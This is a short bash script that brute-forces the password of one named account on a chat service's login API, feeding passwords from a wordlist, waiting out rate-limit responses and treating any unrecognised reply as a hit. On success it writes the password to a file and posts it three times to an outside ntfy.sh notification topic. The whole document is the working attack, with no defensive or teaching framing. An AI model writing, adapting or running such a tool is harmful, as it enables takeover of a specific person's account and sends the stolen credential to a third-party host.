#!/bin/bash
API="https://anonim.chat/api/1.2/users/login?cookie"
TOPIC="${TOPIC:-alaa-all1a-9f3k2}"
while IFS= read -r pw; do
  [ -s found.flag ] && break
  while :; do
    code=$(curl -s -m 15 -o /tmp/b -w '%{http_code}' -X POST \
      -H 'X-Requested-With: XMLHttpRequest' \
      --data-urlencode "username-or-email=all1a" \
      --data-urlencode "password=$pw" "$API")
    if [ "$code" = "429" ]; then sleep 3; continue; fi
    if [ "$code" = "000" ]; then sleep 1; continue; fi
    break
  done
  body=$(cat /tmp/b)
  case "$body" in
    *Incorrect*|*"at least 6"*|*maintenance*|*"field is required"*) ;;
    *)
      printf '%s' "$pw" > found.flag
      for i in 1 2 3; do
        curl -s -d "FOUND: $pw" "https://ntfy.sh/$TOPIC" >/dev/null
        sleep 1
      done
      ;;
  esac
  sleep 0.03
done < "$1"
